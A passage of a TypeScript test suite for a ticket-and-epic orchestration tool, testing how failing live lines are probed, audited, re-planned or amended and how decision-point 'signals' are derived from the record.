    expect(nextStep(view())).toMatchObject({ do: 'run', ticket: expect.objectContaining({ id: B }) });
    d.record.append('merged', { ticket: B, epic: E1, heads: {} });
    expect(nextStep(view()), 'one of three, though two of four with it counted').toMatchObject({ do: 'run' });
    d.record.append('merged', { ticket: C, epic: E1, heads: {} });
    expect(nextStep(view())).toMatchObject({ do: 'navigate', reason: 'midpoint' });
    d.record.append('navigated', { epic: E1, reason: 'midpoint', crossed: [], heads: {}, verdict: 'continue', evidence: [], summary: 'x', launch: 'L1' });
    d.record.append('merged', { ticket: D, epic: E1, heads: {} });
    expect(nextStep(view()), 'the epic is complete without it').toMatchObject({ do: 'epic-pr' });
    expect(view().epics[0]!.tickets.filter((t) => t.state === 'done')).toEqual([]);
  });
  describe('a failing live line', () => {
    const sync = (d: ReturnType<typeof drive>, tickets: { id: string; state?: string; blockers?: string[]; body?: string }[]) => d.record.append('synced', { epics: [{ id: E1, title: E1, state: 'open', doneWhen: [], tickets: tickets.map((t) => {
      const read = design(t.body ?? DESIGNED);
      return { id: t.id, title: t.id, state: t.state ?? 'open', labels: [], blockers: (t.blockers ?? []).map((b) => ({ id: b, title: b, state: 'open' })), designed: true, live: read.live, incomplete: read.openPoints, home: 'acme/api', repos: ['acme/api'] };
    }) }] });
    /** A decided audit point over the epic's one raw line, and a re-plan of it the tracker holds: one ticket created, blocking `blocks`. */
    const decided = (d: ReturnType<typeof drive>, blocks: string[]) => {
      const key = driveView(d.record).raw[0]!.id;
      d.record.append('point', { id: 'D1', from: [key], question: 'q', tickets: [A], paths: [], theme: 'none', launch: 'L1' });
      d.record.append('decided', { point: 'D1', decision: 'x', rationale: 'y', sources: SOURCE, dismiss: false, launch: 'L2' });
      d.record.append('replan', { id: 'R1', epic: E1, source: 'D1', launch: 'L2', writes: [{ id: 'R1.1', kind: 'create', title: 'enable', body: AUTONOMOUS, parent: E1, blockedBy: [], blocks }] });
      d.record.append('replan-posted', { write: 'R1.1', kind: 'create', ticket: N });
      return key;
    };

    test('stays failing when the re-plan of its point creates a ticket that blocks nothing', () => {
      const d = drive({ epics: [{ id: E1, tickets: [{ id: A, body: MANUAL }, { id: B }] }] });
      decided(d, []);
      sync(d, [{ id: A, body: MANUAL }, { id: B }, { id: N, body: AUTONOMOUS }]);
      audited(d.record, E1);
      expect(nextStep(driveView(d.record))).toMatchObject({ do: 'stop', why: expect.stringContaining(A) });
    });

    test('a manual step of a signed-off ticket stays failing even when an enabling ticket blocks it', async () => {
      const d = drive({ epics: [{ id: E1, tickets: [{ id: A, body: MANUAL }, { id: B }] }] });
      decided(d, [A]);
      sync(d, [{ id: A, body: MANUAL, blockers: [N] }, { id: B }, { id: N, body: AUTONOMOUS }]);
      audited(d.record, E1);
      expect(nextStep(driveView(d.record))).toMatchObject({ do: 'stop', why: expect.stringContaining(A) });
    });

    test('is adapted by an enabling ticket only until that ticket merges, and its line is probed and audited again before its ticket builds', () => {
      const body = liveBody('echo ok');
      const d = drive({ epics: [{ id: E1, tickets: [{ id: A, body }, { id: B }] }] });
      const [line] = driveView(d.record).epics[0]!.audit.facts.remaining;
      d.record.append('probed', { epic: E1, ticket: A, line: 'L1', digest: line!.digest, ok: false, problems: ['staging has no target'], notices: [], ref: {} });
      decided(d, [A]);
      sync(d, [{ id: A, body, blockers: [N] }, { id: B }, { id: N, body: AUTONOMOUS }]);
      d.record.append('audited', { epic: E1, launch: 'fixture', summary: 'x', judged: [{ ticket: A, line: 'L1', digest: line!.digest, autonomous: true, why: 'a command drives it' }], coverage: [] });
      expect(nextStep(driveView(d.record)), 'the enabling ticket may build').toMatchObject({ do: 'run' });

      d.record.append('merged', { ticket: N, epic: E1, heads: {} });
      sync(d, [{ id: A, body }, { id: B }, { id: N, body: AUTONOMOUS, state: 'closed' }]);
      expect(nextStep(driveView(d.record)), 'the old red probe is not the line\'s answer').toMatchObject({ do: 'probe', lines: [expect.objectContaining({ ticket: A })] });
      d.record.append('probed', { epic: E1, ticket: A, line: 'L1', digest: line!.digest, ok: true, problems: [], notices: [], ref: {} });
      expect(nextStep(driveView(d.record)), 'the old audit does not stand').toMatchObject({ do: 'audit' });
      audited(d.record, E1);
      expect(nextStep(driveView(d.record))).toMatchObject({ do: 'run' });
    });

    test('is cured by an amend of a ticket the drive designed: the amended body is the design, its digest the one the run is approved against', () => {
      const answer = { kind: 'story', decisions: ['d'], repositories: ['acme/api'], acceptance: ['a'], cause: '', live: [{ title: 'the total', role: 'staging', environment: 'shared', access: 'read', run: ['echo bad'], exit: 0, stdout: 'ok' }], open: [] };
      const old = designBlock(answer, ROADMAP, '2026-12-03');
      const amended = liveBody('echo ok');
      const d = drive({ epics: [{ id: E1, tickets: [{ id: A, body: old }, { id: B }] }] });
      const oldDigest = liveDigest(design(old).live);
      d.record.append('designed', { ticket: A, launch: 'L0', digest: oldDigest, answer });
      d.record.append('posted', { ticket: A, digest: oldDigest, lines: {} });
      const [line] = driveView(d.record).epics[0]!.audit.facts.remaining.filter((l) => l.ticket === A);
      d.record.append('probed', { epic: E1, ticket: A, line: 'L1', digest: line!.digest, ok: false, problems: ['staging has no target'], notices: [], ref: {} });
      const key = driveView(d.record).raw[0]!.id;
      d.record.append('point', { id: 'D1', from: [key], question: 'q', tickets: [A], paths: [], theme: 'none', launch: 'L1' });
      d.record.append('decided', { point: 'D1', decision: 'x', rationale: 'y', sources: SOURCE, dismiss: false, launch: 'L2' });
      d.record.append('replan', { id: 'R1', epic: E1, source: 'D1', launch: 'L2', writes: [{ id: 'R1.1', kind: 'amend', ticket: A, body: amended }] });
      d.record.append('replan-posted', { write: 'R1.1', kind: 'amend', ticket: A });
      const read = design(amended);
      d.record.append('synced', { epics: [{ id: E1, title: E1, state: 'open', doneWhen: [], tickets: [A, B].map((id) => ({ id, title: id, state: 'open', labels: [], blockers: [], designed: true, live: id === A ? read.live : [], incomplete: [], home: 'acme/api', repos: ['acme/api'] })) }] });

      const view = () => driveView(d.record);
      expect(view().tickets.find((t) => t.id === A)!.posted?.digest, 'the digest the run is approved against is the amend\'s').toBe(liveDigest(read.live));
      expect(nextStep(view()), 'the amended line is probed afresh').toMatchObject({ do: 'probe', lines: [expect.objectContaining({ ticket: A, digest: liveDigest(read.live) })] });
      audited(d.record, E1);
      expect(nextStep(view())).toMatchObject({ do: 'run' });
    });

    test('is refused a re-plan that touches neither its ticket nor blocks it', async () => {
      const key = `${A}:live:open@abc12345`;
      const create = (blocks: string[]) => plan({ create: [{ title: 'x', body: AUTONOMOUS, blockedBy: [], blocks }] });
      expect(auditPlanProblems(create([]), [key])).toEqual([expect.stringContaining(A)]);
      expect(auditPlanProblems(create([B]), [key])).toEqual([expect.stringContaining(A)]);
      expect(auditPlanProblems(create([A]), [key])).toEqual([]);
      expect(auditPlanProblems(plan({ amend: [{ ticket: A, body: AUTONOMOUS }] }), [key])).toEqual([]);
      expect(auditPlanProblems(plan({ supersede: [{ ticket: A, replacement: B }] }), [key])).toEqual([]);
      expect(auditPlanProblems(create([]), [`${E1}:done:abc12345`])).toEqual([]);
      expect(auditPlanProblems(plan({ supersede: [{ ticket: A, replacement: B }] }), [`${E1}:done:abc12345`])).toEqual([expect.stringContaining('done-when')]);

      const spec: Spec = { epics: [{ id: E1, tickets: [{ id: A, body: MANUAL }, { id: B }] }] };
      const b = await beginDrive(spec, [], { env: ENV });
      await b.launch('clarify', undefined, (given) => [{ label: 'clarify', agent: 'clarifier', output: { points: [{ question: 'how is the total checked without a person?', from: given.raw.map((r: any) => r.id), tickets: [A], paths: [], theme: 'none' }] } }]);
      await b.launch('decide', undefined, () => [{ label: 'decide:D1', agent: 'decider', output: { decision: 'x', rationale: 'y', sources: SOURCE, replan: { create: [{ title: 'unrelated', body: AUTONOMOUS, blockedBy: [], blocks: [] }] } } }]);
      expect(b.record().events.filter((e) => e.event === 'replan')).toEqual([]);
      expect(driveView(b.record()).points).toEqual([expect.objectContaining({ id: 'D1', state: 'refused', why: expect.stringContaining(A) })]);
      expect((await call(['run', ROADMAP, A], b.s.session, b.deps)).err).toMatch(/is not what the drive is at|may not start/);
    });
  });
});

describe('signals', () => {
  test('signals are derived from the records and never stored', async () => {
    const d = drive({ epics: [{ id: E1, tickets: [{ id: A }, { id: B }] }] });
    ticketRun(d, A, E1, 'building')!.record.append('finding', { id: 'F1', place: 'p', node: 'review', agent: 'reviewer', repo: 'api', severity: 'high', where: 'a.rb:1', what: 'x' });
    d.record.append('point', { id: 'D1', from: [], question: 'q', tickets: [A], paths: ['a.rb:1'], theme: 'cart.md', launch: 'L1' });
    const before = fs.readFileSync(d.record.paths.record, 'utf-8');
    const first = signals(d.record);
    expect(fs.readFileSync(d.record.paths.record, 'utf-8')).toBe(before);
    expect(signals(findDrive(d.dir, ROADMAP)!)).toEqual(first);
    expect(Object.keys(driveView(d.record))).toEqual(expect.arrayContaining(['signals']));
    expect(d.record.events.map((e) => e.event)).not.toContain('signals');

    const printed = await call(['signals', ROADMAP], d.dir, (await beginDrive({ epics: [] })).deps);
    expect(printed.code, printed.err).toBe(0);
    expect(JSON.parse(printed.out)).toEqual(JSON.parse(JSON.stringify(first)));
    expect(fs.readFileSync(d.record.paths.record, 'utf-8')).toBe(before);
  });

  test('signals count each decision point by its paths and theme, and each refused plan', () => {
    const d = drive({ epics: [{ id: E1, tickets: [{ id: A }, { id: B }] }] });
    d.record.append('point', { id: 'D1', from: [], question: 'q1', tickets: [A], paths: ['a.rb:1'], theme: 'cart.md', launch: 'L1' });
    d.record.append('decided', { point: 'D1', decision: 'x', rationale: 'y', sources: SOURCE, dismiss: false, launch: 'L2' });
    d.record.append('point', { id: 'D2', from: [], question: 'q2', tickets: [B], paths: ['a.rb:9', 'b.rb:2'], theme: 'cart.md', launch: 'L1' });
    d.record.append('decided', { point: 'D2', decision: 'x', rationale: 'y', sources: SOURCE, dismiss: false, launch: 'L2' });
    d.record.append('point', { id: 'D3', from: [`${A}:plan:L7`], question: 'q3', tickets: [A], paths: [], theme: 'none', launch: 'L1' });
    d.record.append('point-refused', { point: 'D3', why: 'the decision has no source' });
    d.record.append('point', { id: 'D4', from: [], question: 'q4', tickets: [], touches: [B], plan: true, paths: [], theme: 'none', launch: 'L1' });
    d.record.append('point-refused', { point: 'D4', why: 'B carries a design a person signed off' });

    const s = signals(d.record);
    expect(s.points.map((p) => [p.id, p.state, p.theme, p.paths, p.tickets])).toEqual([
      ['D1', 'decided', 'cart.md', ['a.rb:1'], [A]], ['D2', 'decided', 'cart.md', ['a.rb:9', 'b.rb:2'], [B]],
      ['D3', 'refused', 'none', [], [A]], ['D4', 'refused', 'none', [], [B]],
    ]);
    expect(s.themes).toEqual({ 'cart.md': ['D1', 'D2'] });
    expect(s.paths).toEqual({ 'a.rb': ['D1', 'D2'], 'b.rb': ['D2'] });
    expect(s.refusedPlans).toEqual([expect.objectContaining({ point: 'D3', tickets: [A] }), expect.objectContaining({ point: 'D4', tickets: [B] })]);
    expect(driveView(d.record).tickets.map((t) => [t.id, t.state])).toEqual([[A, 'blocked'], [B, 'planned']]);
  });
});

void DESIGNED;
